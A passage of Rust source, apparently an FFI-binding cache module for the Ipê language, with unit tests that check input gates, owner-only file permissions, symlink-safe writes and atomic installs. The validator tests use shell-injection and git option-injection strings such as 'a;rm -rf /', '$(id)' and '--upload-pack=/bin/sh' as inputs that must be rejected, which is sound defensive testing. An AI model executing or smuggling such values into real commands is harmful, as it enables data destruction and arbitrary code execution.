/// The rendered `[dependencies]` lines of [`cargo_deps`], in the same order.
///
/// # Errors
///
/// Exactly those of [`cargo_deps`].
pub fn cargo_dep_lines(pkg: &PkgInfo, cache: &FfiCache) -> Result<Vec<String>, Diagnostic> {
    Ok(cargo_deps(pkg, cache)?
        .iter()
        .map(CargoDep::render)
        .collect())
}

// ── S4 sentinel DCE ─────────────────────────────────────────────────────────

/// Text-slice a `_bindings.rs` on the wrapper sentinels, keeping preamble
/// unconditionally and only the REACHED wrapper regions.
///
/// No Rust is parsed. Conservative-keep: anything outside a well-formed
/// BEGIN/END pair (including a malformed region) is kept, so the shake can
/// never under-keep (an under-bind); over-keep is dead code cargo strips.
#[must_use]
pub fn shake_bindings(source: &str, reached: &BTreeSet<String>) -> String {
    let mut out = String::with_capacity(source.len());
    let mut skipping = false;
    for line in source.lines() {
        if let Some(ref_name) = line.trim_end().strip_prefix(WRAPPER_SENTINEL_PREFIX) {
            skipping = !reached.contains(ref_name);
        }
        let is_end = line.trim_end() == WRAPPER_END_SENTINEL;
        if !skipping {
            out.push_str(line);
            out.push('\n');
        }
        if is_end {
            skipping = false;
        }
    }
    out
}

#[cfg(test)]
mod tests {
    /// Whether the cache entry `name` is a write-in-progress `.tmp` file.
    fn is_tmp(name: &str) -> bool {
        std::path::Path::new(name)
            .extension()
            .is_some_and(|ext| ext == "tmp")
    }

    use super::*;
    use serde_json::json;

    // ── source gates ────────────────────────────────────────────────────

    #[test]
    fn crate_name_gate_kills_shell_shapes() {
        assert!(CrateName::parse("semver").is_ok());
        assert!(CrateName::parse("serde-json").is_ok());
        assert!(CrateName::parse("box_1").is_ok());
        for bad in ["", "a b", "a;rm -rf /", "a$(x)", "名前", "a/b"] {
            assert!(
                matches!(
                    CrateName::parse(bad),
                    Err(Diagnostic::SourceRejected {
                        defect: SourceDefect::CrateNameIllegal,
                        ..
                    })
                ),
                "{bad:?} must be rejected"
            );
        }
    }

    #[test]
    fn git_gate_enforces_scheme_host_allowlist_and_single_pin() {
        let hosts = HostAllowlist::default();
        let none = RawGitPin::default();
        let ok =
            GitSource::parse("https://github.com/acme/mylib", &none, &hosts).expect("accepted");
        assert_eq!(ok.host(), "github.com");
        assert_eq!(*ok.pin(), GitPin::Default);

        let http = GitSource::parse("http://github.com/acme/mylib", &none, &hosts);
        assert!(matches!(
            http,
            Err(Diagnostic::SourceRejected {
                defect: SourceDefect::SchemeNotHttps,
                ..
            })
        ));
        let file = GitSource::parse("file:///etc/passwd", &none, &hosts);
        assert!(matches!(
            file,
            Err(Diagnostic::SourceRejected {
                defect: SourceDefect::SchemeNotHttps,
                ..
            })
        ));
        let evil_host = GitSource::parse("https://evil$host/x", &none, &hosts);
        assert!(matches!(
            evil_host,
            Err(Diagnostic::SourceRejected {
                defect: SourceDefect::HostCharsetIllegal { .. },
                ..
            })
        ));
        let off_list = GitSource::parse("https://example.com/acme/mylib", &none, &hosts);
        assert!(matches!(
            off_list,
            Err(Diagnostic::SourceRejected {
                defect: SourceDefect::HostNotAllowlisted { .. },
                ..
            })
        ));
        let two_pins = RawGitPin {
            rev: Some("abc".into()),
            tag: Some("v1".into()),
            ..RawGitPin::default()
        };
        let multi = GitSource::parse("https://github.com/acme/mylib", &two_pins, &hosts);
        assert!(matches!(
            multi,
            Err(Diagnostic::SourceRejected {
                defect: SourceDefect::MultiplePins { present },
                ..
            }) if present == vec!["rev", "tag"]
        ));
        // An option-shaped pin value can never reach an argv.
        let opt_pin = RawGitPin {
            rev: Some("--upload-pack=/bin/sh".into()),
            ..RawGitPin::default()
        };
        let inj = GitSource::parse("https://github.com/acme/mylib", &opt_pin, &hosts);
        assert!(matches!(
            inj,
            Err(Diagnostic::SourceRejected {
                defect: SourceDefect::PinIllegal { .. },
                ..
            })
        ));
    }

    #[test]
    fn host_allowlist_override_replaces_the_default() {
        let hosts = HostAllowlist::from_override("example.com, github.com");
        assert_eq!(hosts.hosts(), ["example.com", "github.com"]);
        let ok = GitSource::parse(
            "https://example.com/acme/mylib",
            &RawGitPin::default(),
            &hosts,
        );
        assert!(ok.is_ok());
        // Empty override keeps the default.
        assert_eq!(HostAllowlist::from_override("  "), HostAllowlist::default());
    }

    #[test]
    fn inspector_argv_is_typed_and_shell_free() {
        let krate = CrateSpec::parse("semver").expect("legal");
        let hosts = HostAllowlist::default();
        let git = GitSource::parse(
            "https://github.com/acme/semver",
            &RawGitPin {
                tag: Some("v1.0.26".into()),
                ..RawGitPin::default()
            },
            &hosts,
        )
        .expect("accepted");
        let argv = inspector_argv(&krate, &["std".to_owned()], Some(&git), false, false);
        let rendered: Vec<String> = argv
            .iter()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        assert_eq!(
            rendered,
            vec![
                "--features",
                "std",
                "--git",
                "https://github.com/acme/semver",
                "--tag",
                "v1.0.26",
                "semver"
            ]
        );
        // The fetch phase prepends `--fetch-only`.
        let fetch = inspector_argv(&krate, &[], None, false, true);
        assert_eq!(
            fetch.first().map(|a| a.to_string_lossy().into_owned()),
            Some("--fetch-only".to_owned())
        );
        assert_eq!(
            fetch.last().map(|a| a.to_string_lossy().into_owned()),
            Some("semver".to_owned())
        );
    }

    #[test]
    fn crate_spec_carries_an_exact_version_pin_and_gates_its_charset() {
        let spec = CrateSpec::parse("async-stripe@=1.0.0-rc.6").expect("legal");
        assert_eq!(spec.name().as_str(), "async-stripe");
        assert_eq!(spec.inspector_arg(), "async-stripe@=1.0.0-rc.6");
        let argv = inspector_argv(&spec, &[], None, false, false);
        assert_eq!(
            argv.last().map(|a| a.to_string_lossy().into_owned()),
            Some("async-stripe@=1.0.0-rc.6".to_owned())
        );
        // The version half is gated to the semver charset — a shell/TOML
        // metacharacter cannot reach the argv.
        for bad in ["stripe@", "stripe@1.0\"", "stripe@$(id)", "@1.0", "a@b@c"] {
            assert!(CrateSpec::parse(bad).is_err(), "{bad} must be rejected");
        }
        // A bare name still parses and renders unversioned.
        let bare = CrateSpec::parse("uuid").expect("legal");
        assert_eq!(bare.inspector_arg(), "uuid");
    }

    // ── cache + artifacts ───────────────────────────────────────────────

    fn semver_json() -> String {
        json!({
            "pkg": "semver",
            "name": "semver",
            "version": "1.0.26",
            "functions": [
                {
                    "name": "parse",
                    "params": [{"name": "text", "type": "String", "ipeType": "String", "rustType": "&str"}],
                    "results": [{"name": "", "type": "Result Error Version", "rustType": "Result<Version, Error>"}],
                    "effect": "fallible"
                },
                {
                    "name": "confused",
                    "effect": "pure",
                    "isField": true,
                    "isEnumCtor": true,
                    "enumVariant": "V",
                    "enumKind": "unit"
                }
            ],
            "errors": [],
            "notes": ["facade guidance"],
            "transitiveDeps": [
                {"ident": "semver", "name": "semver", "version": "1.0.26"},
                {"ident": "serde_json", "name": "serde-json", "version": "1.0.145"}
            ],
            "features": ["std"]
        })
        .to_string()
    }

    fn semver_pkg() -> PkgInfo {
        PkgInfo::decode_json(&semver_json()).expect("decodes")
    }

    /// A cache for registry-only rendering: never consulted for a jail, so
    /// its project root need not exist.
    fn registry_cache() -> FfiCache {
        FfiCache::at_project_root(Path::new("/nonexistent-ipe-project"))
    }

    /// Every artifact path of `paths`, the seven `write_package` writes.
    #[cfg(unix)]
    fn every_artifact(paths: &ArtifactPaths) -> [&Path; 7] {
        [
            &paths.ipei,
            &paths.kernel_json,
            &paths.bindings,
            &paths.coverage,
            &paths.interface,
            &paths.consumer,
            &paths.pkg_json,
        ]
    }

    /// The permission bits granting access to a file's group or to others.
    #[cfg(unix)]
    const GROUP_OR_OTHER: u32 = 0o077;

    /// Whether the entry at `path`, not followed, grants no permission bit outside `allowed`.
    ///
    /// `allowed` is an owner-only mode, so a pass also means nothing is
    /// granted to the entry's group or to others.
    #[cfg(unix)]
    fn within(path: &Path, allowed: u32) -> bool {
        use std::os::unix::fs::PermissionsExt as _;
        const PERMISSION_BITS: u32 = 0o7777;
        let mode = std::fs::symlink_metadata(path)
            .expect("stat")
            .permissions()
            .mode();
        mode & PERMISSION_BITS & !allowed == 0
    }

    /// Whether the directory at `path`, not followed, is within [`PRIVATE_DIR_MODE`].
    #[cfg(unix)]
    fn private_dir(path: &Path) -> bool {
        within(path, PRIVATE_DIR_MODE)
    }

    /// Whether the artifact at `path`, not followed, is within [`PRIVATE_FILE_MODE`].
    #[cfg(unix)]
    fn owner_only(path: &Path) -> bool {
        within(path, PRIVATE_FILE_MODE)
    }

    #[cfg(unix)]
    #[test]
    fn write_package_creates_owner_only_directories_and_artifacts() {
        use std::os::unix::fs::{PermissionsExt as _, symlink};
        assert_eq!(
            PRIVATE_DIR_MODE & GROUP_OR_OTHER,
            0,
            "the directory mode is owner-only"
        );
        assert_eq!(
            PRIVATE_FILE_MODE & GROUP_OR_OTHER,
            0,
            "the artifact mode is owner-only"
        );
        let tmp =
            ipe_test_temp::temp_root().join(format!("ipe-ffi-cache-modes-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        std::fs::create_dir_all(&tmp).expect("scratch project root");
        let cache = FfiCache::at_project_root(&tmp);
        let pkg = semver_pkg();
        let paths = cache.write_package(&pkg, &semver_json()).expect("writes");
        let mut level = tmp.clone();
        for component in FFI_CACHE_COMPONENTS {
            level.push(component);
            assert!(private_dir(&level), "{} is owner-only", level.display());
        }
        for artifact in every_artifact(&paths) {
            assert!(owner_only(artifact), "{} is owner-only", artifact.display());
        }

        std::fs::set_permissions(&paths.bindings, std::fs::Permissions::from_mode(0o644))
            .expect("widen an existing artifact");
        assert!(
            !owner_only(&paths.bindings),
            "control: the widened artifact is not owner-only"
        );
        let outside = tmp.join("outside.json");
        std::fs::write(&outside, "kept").expect("write link target");
        std::fs::remove_file(&paths.pkg_json).expect("remove artifact");
        symlink(&outside, &paths.pkg_json).expect("plant symlink");
        cache.write_package(&pkg, &semver_json()).expect("rewrites");
        for artifact in every_artifact(&paths) {
            assert!(owner_only(artifact), "{} is owner-only", artifact.display());
        }
        assert!(
            std::fs::symlink_metadata(&paths.pkg_json)
                .expect("stat")
                .file_type()
                .is_file(),
            "the planted link is replaced by a regular file"
        );
        assert_eq!(
            std::fs::read_to_string(&outside).expect("read link target"),
            "kept",
            "nothing is written through the planted link"
        );
        let _ = std::fs::remove_dir_all(&tmp);
    }

    /// A fresh scratch directory named for `tag` and this process.
    fn scratch_dir(tag: &str) -> PathBuf {
        let dir = ipe_test_temp::temp_root().join(format!("ipe-ffi-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("scratch directory");
        dir
    }

    /// The entry names under `dir`, sorted; empty when `dir` is absent.
    #[cfg(unix)]
    fn names_under(dir: &Path) -> Vec<String> {
        let mut names: Vec<String> = std::fs::read_dir(dir)
            .map(|entries| {
                entries
                    .map(|entry| {
                        entry
                            .expect("list entry")
                            .file_name()
                            .to_string_lossy()
                            .into_owned()
                    })
                    .collect()
            })
            .unwrap_or_default();
        names.sort();
        names
    }

    #[cfg(unix)]
    #[test]
    fn a_linked_cache_level_never_redirects_a_write_or_a_removal() {
        use std::os::unix::fs::symlink;
        let pkg = semver_pkg();
        let names = ArtifactNames::for_slug(&slug_of(&pkg));
        for (index, linked) in FFI_CACHE_COMPONENTS.iter().enumerate() {
            let root = scratch_dir(&format!("linked-level-root-{index}"));
            let outside = scratch_dir(&format!("linked-level-outside-{index}"));
            let mut level = root.clone();
            for component in FFI_CACHE_COMPONENTS.iter().take(index) {
                level.push(component);
                std::fs::create_dir(&level).expect("create a real level");
            }
            let mut target = outside.clone();
            for component in FFI_CACHE_COMPONENTS.iter().skip(index.saturating_add(1)) {
                target.push(component);
            }
            std::fs::create_dir_all(&target).expect("the rest of the chain, outside");
            symlink(&outside, level.join(linked)).expect("plant a link at one level");
            let cache = FfiCache::at_project_root(&root);

            let refused = cache.write_package(&pkg, &semver_json());
            assert!(
                matches!(refused, Err(Diagnostic::ArtifactIo { .. })),
                "level {linked}: {refused:?}"
            );
            assert!(
                names_under(&target).is_empty(),
                "level {linked}: nothing is written through the link"
            );

            std::fs::write(target.join(&names.pkg_json), "kept").expect("an outside file");
            let refused = cache.remove_package(&slug_of(&pkg));
            assert!(
                matches!(refused, Err(Diagnostic::ArtifactIo { .. })),
                "level {linked}: {refused:?}"
            );
            assert_eq!(
                std::fs::read_to_string(target.join(&names.pkg_json)).expect("read outside"),
                "kept",
                "level {linked}: nothing is removed through the link"
            );
            let _ = std::fs::remove_dir_all(&root);
            let _ = std::fs::remove_dir_all(&outside);
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_cache_level_that_is_a_file_refuses_the_write() {
        let root = scratch_dir("file-level");
        std::fs::write(root.join(CACHE_NAMESPACE_DIR), "").expect("a file where a level belongs");
        let refused = FfiCache::at_project_root(&root).write_package(&semver_pkg(), &semver_json());
        assert!(
            matches!(refused, Err(Diagnostic::ArtifactIo { .. })),
            "{refused:?}"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    /// The installable inspection of the package `name`.
    #[cfg(unix)]
    fn installable(name: &str) -> Installable {
        Installable::decode(&named_json(name)).expect("a fixture document is installable")
    }

    #[cfg(unix)]
    #[test]
    fn a_set_whose_second_slug_is_held_writes_none_of_it() {
        let root = scratch_dir("set-held-slug");
        let cache = FfiCache::at_project_root(&root);
        install_set(&cache, vec![installable("serde_json")]).expect("the occupant installs");
        let before = names_under(cache.root());
        let refused = install_set(
            &cache,
            vec![installable("alpha"), installable("Serde-Json")],
        );
        assert!(
            matches!(refused, Err(Diagnostic::SlugCollision { .. })),
            "{refused:?}"
        );
        assert_eq!(
            names_under(cache.root()),
            before,
            "the first package of a refused set is never written"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn a_set_naming_one_slug_twice_is_refused_before_any_write() {
        let root = scratch_dir("set-twice");
        let cache = FfiCache::at_project_root(&root);
        let refused = install_set(
            &cache,
            vec![installable("Serde-Json"), installable("serde_json")],
        );
        assert!(
            matches!(refused, Err(Diagnostic::SlugCollision { .. })),
            "{refused:?}"
        );
        assert!(
            names_under(cache.root()).is_empty(),
            "nothing is written: {:?}",
            names_under(cache.root())
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn a_set_whose_second_artifact_entry_is_a_directory_writes_none_of_it() {
        let root = scratch_dir("set-dir-occupant");
        let cache = FfiCache::at_project_root(&root);
        let beta =
            FfiSlug::of(&PackageName::parse("beta").expect("a package name")).expect("a slug");
        std::fs::create_dir_all(cache.root().join(ArtifactNames::for_slug(&beta).interface))
            .expect("a directory where an artifact belongs");
        let before = names_under(cache.root());
        let refused = install_set(&cache, vec![installable("alpha"), installable("beta")]);
        assert!(
            matches!(refused, Err(Diagnostic::ArtifactIo { .. })),
            "{refused:?}"
        );
        assert_eq!(
            names_under(cache.root()),
            before,
            "no artifact and no staged sibling is left behind"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn a_set_installs_every_package_it_names() {
        let root = scratch_dir("set-whole");
        let cache = FfiCache::at_project_root(&root);
        let installed = install_set(&cache, vec![installable("alpha"), installable("beta")])
            .expect("the set installs");
        assert_eq!(installed.len(), 2, "control: both packages are reported");
        for (_, paths) in &installed {
            for artifact in every_artifact(paths) {
                assert!(artifact.is_file(), "{} is written", artifact.display());
            }
        }
        let _ = std::fs::remove_dir_all(&root);
    }

    /// Every entry under `dir` with its text, so a restored cache compares byte for byte.
    #[cfg(unix)]
    fn texts_under(dir: &Path) -> BTreeMap<String, String> {
        names_under(dir)
            .into_iter()
            .map(|name| {
                let text = std::fs::read_to_string(dir.join(&name)).expect("read an entry");
                (name, text)
            })
            .collect()
    }

    /// The inspection document of the package `name` at `version`.
    #[cfg(unix)]
    fn versioned_json(name: &str, version: &str) -> String {
        json!({
            "pkg": name, "name": name, "version": version,
            "functions": [], "errors": []
        })
        .to_string()
    }

    /// A rename failing midway through a set puts back the earlier install of a slug in the set, never removing it.
    #[cfg(unix)]
    #[test]
    fn a_rename_failing_mid_set_restores_the_earlier_install() {
        let root = scratch_dir("set-mid-rename");
        let cache = FfiCache::at_project_root(&root);
        install_set(&cache, vec![installable("alpha")]).expect("the earlier install");
        let before = texts_under(cache.root());
        let upgraded = PkgInfo::decode_json(&versioned_json("alpha", "0.2.0")).expect("decodes");
        let upgraded_json = versioned_json("alpha", "0.2.0");
        let beta = PkgInfo::decode_json(&named_json("beta")).expect("decodes");
        let beta_json = named_json("beta");
        let mut renames = 0_u32;
        let refused = cache.write_pending_with(
            &[
                (&upgraded, upgraded_json.as_str()),
                (&beta, beta_json.as_str()),
            ],
            |dir: &CacheDir, temp: &str, name: &str| {
                renames = renames.saturating_add(1);
                if renames == 10 {
                    dir.discard(temp);
                    return Err(std::io::ErrorKind::Other.into());
                }
                dir.commit(temp, name)
            },
        );
        assert!(
            matches!(refused, Err(Diagnostic::ArtifactIo { .. })),
            "{refused:?}"
        );
        assert_eq!(
            texts_under(cache.root()),
            before,
            "the earlier install is back byte for byte and nothing else is left"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    /// An undo that cannot put a replaced file back removes the entry, so no package stays recorded at the undone version.
    #[cfg(unix)]
    #[test]
    fn an_undo_that_cannot_restore_leaves_the_package_uncached() {
        let root = scratch_dir("set-undo-unrestorable");
        let cache = FfiCache::at_project_root(&root);
        install_set(&cache, vec![installable("alpha")]).expect("the earlier install");
        let upgrade =
            vec![Installable::decode(&versioned_json("alpha", "0.2.0")).expect("installable")];
        let (_, undone) = install_set_pending(&cache, upgrade).expect("the upgrade writes");
        for name in names_under(cache.root()) {
            if is_tmp(&name) {
                std::fs::remove_file(cache.root().join(&name)).expect("drop a kept-aside sibling");
            }
        }
        undone.undo();
        let after = texts_under(cache.root());
        let pkg_json = ArtifactNames::for_slug(
            &FfiSlug::of(&PackageName::parse("alpha").expect("a name")).expect("a slug"),
        )
        .pkg_json;
        let _ = std::fs::remove_dir_all(&root);
        assert_eq!(
            after.get(&pkg_json),
            None,
            "the undone version is not left recorded: {:?}",
            after.keys()
        );
        assert!(
            after.is_empty(),
            "no artifact of the undone install is left: {:?}",
            after.keys()
        );
    }

    /// A removal undone puts every removed artifact back byte for byte; a kept one leaves nothing.
    #[cfg(unix)]
    #[test]
    fn a_pending_removal_is_undone_unless_kept() {
        let root = scratch_dir("remove-pending");
        let cache = FfiCache::at_project_root(&root);
        install_set(&cache, vec![installable("alpha")]).expect("the install");
        let before = texts_under(cache.root());
        let slug = FfiSlug::of(&PackageName::parse("alpha").expect("a name")).expect("a slug");
        let undone = cache
            .remove_pending(&slug)
            .expect("removes")
            .expect("a cache");
        assert!(
            texts_under(cache.root()).keys().all(|name| is_tmp(name)),
            "control: every artifact is removed while pending"
        );
        undone.undo();
        assert_eq!(texts_under(cache.root()), before, "undo restores");
        let kept = cache
            .remove_pending(&slug)
            .expect("removes")
            .expect("a cache");
        let _: Vec<ArtifactPaths> = kept.keep();
        let after = texts_under(cache.root());
        let _ = std::fs::remove_dir_all(&root);
        assert!(
            after.is_empty(),
            "a kept removal leaves nothing: {:?}",
            after.keys()
        );
    }

    /// An install undone, explicitly or by being dropped unkept, puts back what it replaced; a kept one leaves no kept-aside sibling.
    #[cfg(unix)]
    #[test]
    fn a_pending_install_is_undone_unless_kept() {
        let root = scratch_dir("set-pending");
        let cache = FfiCache::at_project_root(&root);
        install_set(&cache, vec![installable("alpha")]).expect("the earlier install");
        let before = texts_under(cache.root());
        let upgrade = || {
            vec![
                Installable::decode(&versioned_json("alpha", "0.2.0")).expect("installable"),
                installable("beta"),
            ]
        };
        let (_, undone) = install_set_pending(&cache, upgrade()).expect("the upgrade writes");
        undone.undo();
        assert_eq!(texts_under(cache.root()), before, "undo restores");
        let (_, dropped) = install_set_pending(&cache, upgrade()).expect("the upgrade writes");
        drop(dropped);
        assert_eq!(texts_under(cache.root()), before, "drop unkept restores");
        let (_, kept) = install_set_pending(&cache, upgrade()).expect("the upgrade writes");
        let paths = kept.keep();
        assert_eq!(paths.len(), 2, "control: both packages are reported");
        let after = texts_under(cache.root());
        assert!(
            after.keys().all(|name| !is_tmp(name)),
            "no kept-aside sibling outlives a kept install: {:?}",
            after.keys()
        );
        assert_eq!(
            after.get(
                &ArtifactNames::for_slug(
                    &FfiSlug::of(&PackageName::parse("alpha").expect("a name")).expect("a slug")
                )
                .pkg_json
            ),
            Some(&versioned_json("alpha", "0.2.0")),
            "the kept install replaced the earlier one"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    /// How many temporary names past the current one a leftover is planted at.
    #[cfg(unix)]
    const PLANTED_TEMPS: u64 = 256;

    #[cfg(unix)]
    #[test]
    fn a_leftover_at_a_temporary_name_is_replaced_never_written_through() {
        use std::os::unix::fs::symlink;
        let root = scratch_dir("stale-temp");
        let outside = root.join("outside.txt");
        std::fs::write(&outside, "kept").expect("write link target");
        let cache = FfiCache::at_project_root(&root);
        let pkg = semver_pkg();
        let paths = cache.write_package(&pkg, &semver_json()).expect("writes");
        let probe = temp_name("probe");
        let current: u64 = probe
            .rsplit('.')
            .nth(1)
            .and_then(|n| n.parse().ok())
            .expect("the temporary name carries its counter");
        let names = ArtifactNames::for_slug(&slug_of(&pkg));
        let every = [
            &names.ipei,
            &names.kernel_json,
            &names.bindings,
            &names.coverage,
            &names.interface,
            &names.consumer,
            &names.pkg_json,
        ];
        let pid = std::process::id();
        for name in every {
            for next in 1..=PLANTED_TEMPS {
                let temp = format!("{name}.{pid}.{}.tmp", current.saturating_add(next));
                symlink(&outside, cache.root().join(temp)).expect("plant a leftover link");
            }
        }
        cache
            .write_package(&pkg, &semver_json())
            .expect("a leftover at a temporary name does not block the write");
        assert_eq!(
            std::fs::read_to_string(&outside).expect("read link target"),
            "kept",
            "nothing is written through a leftover link"
        );
        for artifact in every_artifact(&paths) {
            assert!(
                std::fs::symlink_metadata(artifact)
                    .expect("stat")
                    .file_type()
                    .is_file(),
                "{} is a regular file",
                artifact.display()
            );
        }
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn cache_round_trip_writes_and_removes_the_four_artifacts() {
        let tmp =
            ipe_test_temp::temp_root().join(format!("ipe-ffi-cache-test-{}", std::process::id()));
        let cache = FfiCache::at_project_root(&tmp);
        let pkg = semver_pkg();
        let paths = cache.write_package(&pkg, &semver_json()).expect("writes");
        for p in [
            &paths.ipei,
            &paths.kernel_json,
            &paths.bindings,
            &paths.coverage,
        ] {
            assert!(p.is_file(), "{} must exist", p.display());
        }
        let ipei = std::fs::read_to_string(&paths.ipei).expect("readable");
        assert!(ipei.starts_with("module Rust.Semver"));
        let coverage = std::fs::read_to_string(&paths.coverage).expect("readable");
        assert!(coverage.contains("Bound functions: 1"), "{coverage}");
        assert!(coverage.contains("Dropped bindings: 1"), "{coverage}");
        assert!(coverage.contains("contradictory shape flags"), "{coverage}");
        assert!(coverage.contains("facade guidance"), "{coverage}");
        cache
            .remove_package(&FfiSlug::parse_canonical("semver").expect("a slug"))
            .expect("removes");
        assert!(!paths.ipei.exists());
        // Idempotent: removing again is fine.
        cache
            .remove_package(&FfiSlug::parse_canonical("semver").expect("a slug"))
            .expect("idempotent");
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn install_refuses_a_failed_closed_inspection() {
        let tmp =
            ipe_test_temp::temp_root().join(format!("ipe-ffi-refuse-test-{}", std::process::id()));
        let cache = FfiCache::at_project_root(&tmp);
        let failed = json!({
            "pkg": "semver",
            "name": "semver",
            "functions": [],
            "errors": ["rustdoc failed"]
        })
        .to_string();
        let r = install_from_inspection(&cache, &failed);
        assert!(matches!(r, Err(Diagnostic::WireMalformed { .. })), "{r:?}");
        assert!(
            !cache.root().exists(),
            "a refused install must write nothing"
        );
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn warm_load_re_derives_byte_identical_bindings() {
        // A normal warm build must produce the SAME src/ffi.rs the install
        // wrote — the re-derivation from pkg.json is byte-identical to the
        // emit_bindings output persisted on disk (the SEAL on the warm path).
        let tmp =
            ipe_test_temp::temp_root().join(format!("ipe-ffi-warm-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        let cache = FfiCache::at_project_root(&tmp);
        let (_pkg, paths) = install_from_inspection(&cache, &semver_json()).expect("installs");
        let on_disk = std::fs::read_to_string(&paths.bindings).expect("readable");
        let catalog = load_catalog(cache.root()).expect("loads");
        let c = catalog.first().expect("one crate");
        assert_eq!(
            c.bindings_source, on_disk,
            "warm re-derivation must be byte-identical to the installed _bindings.rs"
        );
        let _ = std::fs::remove_dir_all(&tmp);
    }

    /// The slug `pkg` folds to.
    #[cfg(unix)]
    fn slug_of(pkg: &PkgInfo) -> FfiSlug {
        FfiSlug::of(pkg.name_pkg()).expect("a fixture package name folds")
    }

    /// The slug `name` folds to, or why it folds to none.
    fn fold(name: &str) -> Result<String, SlugDefect> {
        let name = PackageName::parse(name).expect("a fixture package name");
        FfiSlug::of(&name).map(|slug| slug.as_str().to_owned())
    }

    /// A minimal inspection document for the package `name`.
    fn named_json(name: &str) -> String {
        json!({
            "pkg": name, "name": name, "version": "0.1.0",
            "functions": [], "errors": []
        })
        .to_string()
    }

    #[test]
    fn a_package_name_folds_to_a_legal_module_slug() {
        assert_eq!(fold("semver").as_deref(), Ok("semver"));
        assert_eq!(fold("Serde-Json").as_deref(), Ok("serde_json"));
        assert_eq!(fold("Match").as_deref(), Ok("match_"));
        assert_eq!(fold("self").as_deref(), Ok("self_"));
        assert_eq!(fold("gen").as_deref(), Ok("gen_"));
        assert_eq!(fold("foo_").as_deref(), Ok("foo__"));
        assert_eq!(fold("foo-").as_deref(), Ok("foo__"));
        assert_eq!(fold("match_").as_deref(), Ok("match__"));
    }

    /// Two packages sharing an Ipê module name also share a module slug, so
    /// the slug collision refusal covers module and kernel name collisions.
    #[test]
    fn packages_sharing_a_module_name_share_a_slug() {
        let package = |raw| PackageName::parse(raw).expect("a fixture package name");
        for (first, second) in [("a-b", "a_b"), ("Match", "match"), ("foo-", "foo_")] {
            assert_eq!(
                crate::naming::rust_module_name(&package(first)),
                crate::naming::rust_module_name(&package(second)),
                "{first} / {second}"
            );
            assert_eq!(fold(first), fold(second), "{first} / {second}");
        }
    }

    #[test]
    fn a_package_name_in_the_asserted_shim_namespace_is_refused() {
        for name in [
            "ipe_asserted",
            "ipe-asserted",
            "IPE_Asserted-x",
            "ipe_asserted_const",
            "ipe-asserted-const-pi",
        ] {
            assert_eq!(fold(name), Err(SlugDefect::Reserved), "{name}");
        }
        assert_eq!(fold("ipe-assert").as_deref(), Ok("ipe_assert"));
    }

    #[test]
    fn every_folded_slug_parses_back_to_itself() {
        for name in [
            "semver",
            "Serde-Json",
            "Match",
            "self",
            "gen",
            "foo_",
            "foo__",
            "match_",
            "a1-b2",
        ] {
            let folded = fold(name).expect("folds");
            assert_eq!(
                FfiSlug::parse_canonical(&folded).map(|slug| slug.as_str().to_owned()),
                Ok(folded.clone()),
                "{name}"
            );
        }
    }

    #[test]
    fn a_spelling_no_package_name_folds_to_is_refused_as_a_slug() {
        for (raw, defect) in [
            ("", SlugDefect::Charset),
            ("Semver", SlugDefect::Charset),
            ("serde-json", SlugDefect::Charset),
            ("9lives", SlugDefect::Charset),
            ("a.b", SlugDefect::Charset),
            ("_", SlugDefect::Underscore),
            ("match", SlugDefect::Keyword),
            ("self", SlugDefect::Keyword),
            ("ipe_asserted", SlugDefect::Reserved),
            ("ipe_asserted_const_x", SlugDefect::Reserved),
            ("semver_", SlugDefect::NotCanonical),
        ] {
            assert_eq!(FfiSlug::parse_canonical(raw), Err(defect), "{raw:?}");
        }
    }

    #[test]
    fn a_second_package_on_a_held_slug_is_refused_and_the_occupant_kept() {
        let root = scratch_dir("slug-collision");
        let cache = FfiCache::at_project_root(&root);
        let (_, paths) = install_from_inspection(&cache, &named_json("a-b")).expect("installs");
        let held = std::fs::read_to_string(&paths.pkg_json).expect("occupant");
        let refused = install_from_inspection(&cache, &named_json("a_b"));
        assert!(
            matches!(
                &refused,
                Err(Diagnostic::SlugCollision { slug, installed: Some(installed), incoming })
                    if slug == "a_b" && installed == "a-b" && incoming == "a_b"
            ),
            "{refused:?}"
        );
        assert_eq!(
            std::fs::read_to_string(&paths.pkg_json).expect("occupant"),
            held,
            "the occupant is never overwritten"
        );
        assert!(
            install_from_inspection(&cache, &named_json("a-b")).is_ok(),
            "the occupant's own reinstall is no collision"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn an_undecodable_occupant_is_a_collision_never_overwritten() {
        let root = scratch_dir("slug-undecodable");
        let cache = FfiCache::at_project_root(&root);
        let (_, paths) = install_from_inspection(&cache, &named_json("a-b")).expect("installs");
        std::fs::write(&paths.pkg_json, "{ not json").expect("corrupt the occupant");
        let refused = install_from_inspection(&cache, &named_json("a-b"));
        assert!(
            matches!(
                &refused,
                Err(Diagnostic::SlugCollision {
                    installed: None,
                    ..
                })
            ),
            "{refused:?}"
        );
        let shown = refused
            .as_ref()
            .err()
            .map(ToString::to_string)
            .unwrap_or_default();
        assert!(
            shown.contains("ipe rust remove a-b") && !shown.contains("remove `a crate"),
            "the remedy names the crate being added, never a placeholder: {shown}"
        );
        assert_eq!(
            std::fs::read_to_string(&paths.pkg_json).expect("occupant"),
            "{ not json"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_held_install_lock_holds_the_occupant_probe_until_release() {
        let root = scratch_dir("slug-lock");
        let cache = FfiCache::at_project_root(&root);
        let dir = CacheDir::open(&root, true)
            .ok()
            .flatten()
            .expect("cache opens");
        let held = dir.lock(INSTALL_LOCK_WAIT).expect("lock");
        let (sent, received) = std::sync::mpsc::channel();
        let worker = std::thread::Builder::new()
